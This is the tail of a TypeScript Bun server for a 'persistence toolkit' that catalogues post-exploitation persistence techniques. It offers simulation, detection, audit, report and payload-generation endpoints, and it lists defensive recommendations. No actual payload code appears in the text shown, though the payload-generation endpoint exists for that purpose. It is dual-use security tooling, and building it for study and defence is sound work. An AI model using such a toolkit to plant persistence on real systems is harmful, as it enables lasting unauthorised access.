          avgRisk: Math.round(techniques.reduce((s, t) => s + t.riskScore, 0) / techniques.length),
          highRiskCount: techniques.filter(t => t.riskScore >= 75).length,
          platformsCovered: [...new Set(techniques.map(t => t.platform))].length
        }
      };
  }

  return {
    success: true,
    data: reportData,
    timestamp: generateTimestamp()
  };
}

function generateExecutiveSummary(techniques: PersistenceTechnique[]): string {
  const avgRisk = Math.round(techniques.reduce((s, t) => s + t.riskScore, 0) / techniques.length);
  const maxRisk = Math.max(...techniques.map(t => t.riskScore));
  const platforms = [...new Set(techniques.map(t => t.platform))];
  
  return `This report analyzes ${techniques.length} persistence techniques across ${platforms.length} platform(s): ${platforms.join(', ')}. ` +
    `The analyzed techniques have an average risk score of ${avgRisk}/100, with the highest individual risk being ${maxRisk}/100. ` +
    `Key focus areas should include ${techniques.sort((a, b) => b.riskScore - a.riskScore).slice(0, 3).map(t => t.name).join(', ')}. ` +
    `Immediate defensive measures should prioritize detection and prevention of high-stealth techniques.`;
}

function generateReportRecommendations(techniques: PersistenceTechnique[]): string[] {
  const recs = new Set<string>();
  
  // Platform-specific recommendations
  if (techniques.some(t => t.platform === 'windows')) {
    recs.add("Implement Windows Event Forwarding for registry and service changes");
    recs.add("Deploy Sysmon with comprehensive configuration for process and registry monitoring");
    recs.add("Enable Protected Event Logging to prevent tampering with security logs");
  }
  
  if (techniques.some(t => t.platform === 'linux')) {
    recs.add("Configure auditd for critical system files and directories");
    recs.add("Implement File Integrity Monitoring (FIM) for /etc, /usr/bin, /usr/sbin");
    recs.add("Restrict cron and at to authorized users only");
  }
  
  if (techniques.some(t => t.platform === 'macos')) {
    recs.add("Enable System Integrity Protection (SIP) on all endpoints");
    recs.add("Monitor TCC database changes for authorization modifications");
    recs.add("Use MDM to manage and monitor LaunchAgents/Daemons");
  }
  
  // Category-specific
  if (techniques.some(t => t.category === 'registry')) {
    recs.add("Baseline all registry keys commonly targeted by attackers");
  }
  
  if (techniques.some(t => t.category === 'scheduled')) {
    recs.add("Implement allow-listing for scheduled tasks and cron jobs");
  }
  
  if (techniques.some(t => t.stealthLevel >= 7)) {
    recs.add("Deploy EDR solution capable of detecting advanced persistence mechanisms");
    recs.add("Consider implementing kernel-level monitoring for high-stealth techniques");
  }
  
  // General
  recs.add("Conduct regular persistence audits (quarterly minimum)");
  recs.add("Maintain up-to-date baselines of authorized software and configurations");
  recs.add("Train incident responders on persistence mechanism identification and removal");
  
  return Array.from(recs);
}

// ============================================================================
// HTTP Server Setup
// ============================================================================

const server = Bun.serve({
  port: 3114,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method;

    // CORS headers
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    // Handle CORS preflight
    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // ================================================================
      // GET /health - Health Check
      // ================================================================
      if (path === '/health' && method === 'GET') {
        return Response.json({
          status: 'healthy',
          service: 'SECURITI Persistence Toolkit',
          version: '1.0.0',
          port: 3114,
          uptime: process.uptime(),
          timestamp: generateTimestamp(),
          endpoints: {
            count: 10,
            list: [
              'GET /health',
              'GET /api/techniques',
              'GET /api/techniques/:id',
              'POST /api/simulate',
              'POST /api/detect',
              'POST /api/generate/payload',
              'GET /api/platforms/:platform',
              'POST /api/audit',
              'GET /api/categories',
              'POST /api/report'
            ]
          },
          statistics: {
            totalTechniques: persistenceTechniques.length,
            platforms: ['windows', 'linux', 'macos'],
            categories: ['registry', 'scheduled', 'service', 'file', 'network', 'other']
          }
        }, { headers: corsHeaders });
      }

      // ================================================================
      // GET /api/techniques - List all techniques with optional filters
      // ================================================================
      if (path === '/api/techniques' && method === 'GET') {
        const params = {
          platform: url.searchParams.get('platform') || undefined,
          category: url.searchParams.get('category') || undefined,
          difficulty: url.searchParams.get('difficulty') || undefined,
          persistenceLevel: url.searchParams.get('persistenceLevel') || undefined,
          minRiskScore: url.searchParams.get('minRiskScore') ? parseInt(url.searchParams.get('minRiskScore')!) : undefined,
          maxRiskScore: url.searchParams.get('maxRiskScore') ? parseInt(url.searchParams.get('maxRiskScore')!) : undefined
        };

        const filtered = filterTechniques(params);
        const summary = calculateRiskSummary(filtered);

        return Response.json({
          success: true,
          data: {
            techniques: filtered,
            pagination: {
              total: filtered.length,
              returned: filtered.length,
              filters: params
            },
            summary,
            availableFilters: {
              platforms: ['windows', 'linux', 'macos', 'all'],
              categories: ['registry', 'scheduled', 'service', 'file', 'network', 'other'],
              difficulties: ['easy', 'medium', 'hard', 'expert'],
              persistenceLevels: ['user', 'admin', 'system', 'kernel']
            }
          },
          timestamp: generateTimestamp()
        }, { headers: corsHeaders });
      }

      // ================================================================
      // GET /api/techniques/:id - Get specific technique
      // ================================================================
      const techniqueMatch = path.match(/^\/api\/techniques\/(.+)$/);
      if (techniqueMatch && method === 'GET') {
        const techniqueId = decodeURIComponent(techniqueMatch[1]);
        const technique = findTechnique(techniqueId);

        if (!technique) {
          return Response.json({
            success: false,
            data: null,
            timestamp: generateTimestamp(),
            error: `Technique '${techniqueId}' not found`
          }, { status: 404, headers: corsHeaders });
        }

        return Response.json({
          success: true,
          data: technique,
          timestamp: generateTimestamp()
        }, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/simulate - Simulate persistence mechanism
      // ================================================================
      if (path === '/api/simulate' && method === 'POST') {
        const body = await req.json() as SimulationRequest;
        
        if (!body.techniqueId) {
          return Response.json({
            success: false,
            data: null,
            timestamp: generateTimestamp(),
            error: 'techniqueId is required'
          }, { status: 400, headers: corsHeaders });
        }

        const result = simulatePersistence(body);
        return Response.json(result, { 
          status: result.success ? 200 : 400, 
          headers: corsHeaders 
        });
      }

      // ================================================================
      // POST /api/detect - Check for persistence indicators
      // ================================================================
      if (path === '/api/detect' && method === 'POST') {
        const body = await req.json() as DetectionRequest;
        const result = runDetection(body);
        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/generate/payload - Generate persistence payload
      // ================================================================
      if (path === '/api/generate/payload' && method === 'POST') {
        const body = await req.json() as { techniqueId: string; format?: string };
        
        if (!body.techniqueId) {
          return Response.json({
            success: false,
            data: null,
            timestamp: generateTimestamp(),
            error: 'techniqueId is required'
          }, { status: 400, headers: corsHeaders });
        }

        const result = generatePayload(body);
        return Response.json(result, { 
          status: result.success ? 200 : 400, 
          headers: corsHeaders 
        });
      }

      // ================================================================
      // GET /api/platforms/:platform - Get platform-specific techniques
      // ================================================================
      const platformMatch = path.match(/^\/api\/platforms\/(.+)$/);
      if (platformMatch && method === 'GET') {
        const platform = decodeURIComponent(platformMatch[1]) as string;
        const validPlatforms = ['windows', 'linux', 'macos', 'all'];

        if (!validPlatforms.includes(platform)) {
          return Response.json({
            success: false,
            data: null,
            timestamp: generateTimestamp(),
            error: `Invalid platform. Must be one of: ${validPlatforms.join(', ')}`,
            validPlatforms
          }, { status: 400, headers: corsHeaders });
        }

        const platformTechniques = filterTechniques({ platform });
        const summary = calculateRiskSummary(platformTechniques);

        // Group by category
        const byCategory = platformTechniques.reduce((acc, t) => {
          if (!acc[t.category]) acc[t.category] = [];
          acc[t.category].push(t);
          return acc;
        }, {} as Record<string, PersistenceTechnique[]>);

        return Response.json({
          success: true,
          data: {
            platform,
            techniqueCount: platformTechniques.length,
            techniques: platformTechniques,
            byCategory,
            summary,
            platformInfo: {
              windows: { techniqueCount: filterTechniques({ platform: 'windows' }).length, description: 'Windows OS persistence mechanisms' },
              linux: { techniqueCount: filterTechniques({ platform: 'linux' }).length, description: 'Linux/Unix persistence mechanisms' },
              macos: { techniqueCount: filterTechniques({ platform: 'macos' }).length, description: 'macOS persistence mechanisms' }
            }[platform] || { description: 'Cross-platform techniques' }
          },
          timestamp: generateTimestamp()
        }, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/audit - Audit system for persistence
      // ================================================================
      if (path === '/api/audit' && method === 'POST') {
        const body = await req.json() as AuditRequest;
        const result = runAudit(body);
        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // GET /api/categories - List categories
      // ================================================================
      if (path === '/api/categories' && method === 'GET') {
        const categories = ['registry', 'scheduled', 'service', 'file', 'network', 'other'];
        
        const categoryDetails = categories.map(cat => {
          const catTechniques = filterTechniques({ category: cat });
          return {
            name: cat,
            count: catTechniques.length,
            techniques: catTechniques.map(t => ({ id: t.id, name: t.name, platform: t.platform })),
            avgRisk: Math.round(catTechniques.reduce((s, t) => s + t.riskScore, 0) / catTechniques.length),
            description: getCategoryDescription(cat)
          };
        });

        return Response.json({
          success: true,
          data: {
            categories: categoryDetails,
            totalCategories: categories.length,
            totalTechniques: persistenceTechniques.length
          },
          timestamp: generateTimestamp()
        }, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/report - Generate persistence audit report
      // ================================================================
      if (path === '/api/report' && method === 'POST') {
        const body = await req.json() as ReportRequest;
        
        if (!body.techniques || !Array.isArray(body.techniques) || body.techniques.length === 0) {
          return Response.json({
            success: false,
            data: null,
            timestamp: generateTimestamp(),
            error: 'techniques array is required and must not be empty'
          }, { status: 400, headers: corsHeaders });
        }

        const result = generateReport(body);
        return Response.json(result, { 
          status: result.success ? 200 : 400, 
          headers: corsHeaders 
        });
      }

      // ================================================================
      // Default - 404 Not Found
      // ================================================================
      return Response.json({
        success: false,
        data: null,
        timestamp: generateTimestamp(),
        error: 'Endpoint not found',
        availableEndpoints: {
          'GET': ['/health', '/api/techniques', '/api/techniques/:id', '/api/platforms/:platform', '/api/categories'],
          'POST': ['/api/simulate', '/api/detect', '/api/generate/payload', '/api/audit', '/api/report']
        }
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Server error:', error);
      return Response.json({
        success: false,
        data: null,
        timestamp: generateTimestamp(),
        error: 'Internal server error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`
╔══════════════════════════════════════════════════════════════════╗
║                                                                  ║
║   ███████╗███████╗████████╗██████╗ ██╗██╗  ██╗ █████╗           ║
║   ██╔════╝██╔════╝╚══██╔══╝██╔══██╗██╗██║ ██╔╝██╔══██╗          ║
║   ███████╗█████╗     ██║   ██████╔╝██╗█████╔╝ ███████║          ║
║   ╚════██║██╔══╝     ██║   ██╔══██╗██╗██╔═██╗ ██╔══██║          ║
║   ███████║███████╗   ██║   ██║  ██║██╗██║  ██╗██║  ██║          ║
║   ╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝╚═╝╚═╝  ╚═╝╚═╝  ╚═╝          ║
║                                                                  ║
║   Persistence Toolkit v1.0.0                                    ║
║   Post-Exploitation Persistence Simulation Service               ║
║                                                                  ║
╠══════════════════════════════════════════════════════════════════╣
║                                                                  ║
║   Server running on: http://localhost:${server.port}                    ║
║   Health check:     http://localhost:${server.port}/health               ║
║   Total techniques: ${persistenceTechniques.length.toString().padEnd(43)}║
║                                                                  ║
║   Available Endpoints:                                          ║
║   • GET  /health                 Health check                   ║
║   • GET  /api/techniques         List all techniques            ║
║   • GET  /api/techniques/:id     Get technique details          ║
║   • POST /api/simulate           Simulate persistence           ║
║   • POST /api/detect             Detect indicators             ║
║   • POST /api/generate/payload   Generate payload code          ║
║   • GET  /api/platforms/:plat    Filter by platform             ║
║   • POST /api/audit              Run persistence audit          ║
║   • GET  /api/categories         List categories                ║
║   • POST /api/report             Generate report                ║
║                                                                  ║
╚══════════════════════════════════════════════════════════════════╝
`);

function getCategoryDescription(category: string): string {
  const descriptions: Record<string, string> = {
    registry: 'Registry-based persistence including Run keys, COM hijacking, and notification changes',
    scheduled: 'Scheduled task persistence including cron, Task Scheduler, and timers',
    service: 'Service-based persistence including Windows services, systemd, and init scripts',
    file: 'File system persistence including DLL hijacking, shortcuts, and profile modification',
    network: 'Network-based persistence including SSH keys, backdoors, and C2 channels',
    other: 'Other persistence mechanisms including WMI, kernel modules, and advanced techniques'
  };
  return descriptions[category] || 'Unknown category';
}

export { server };
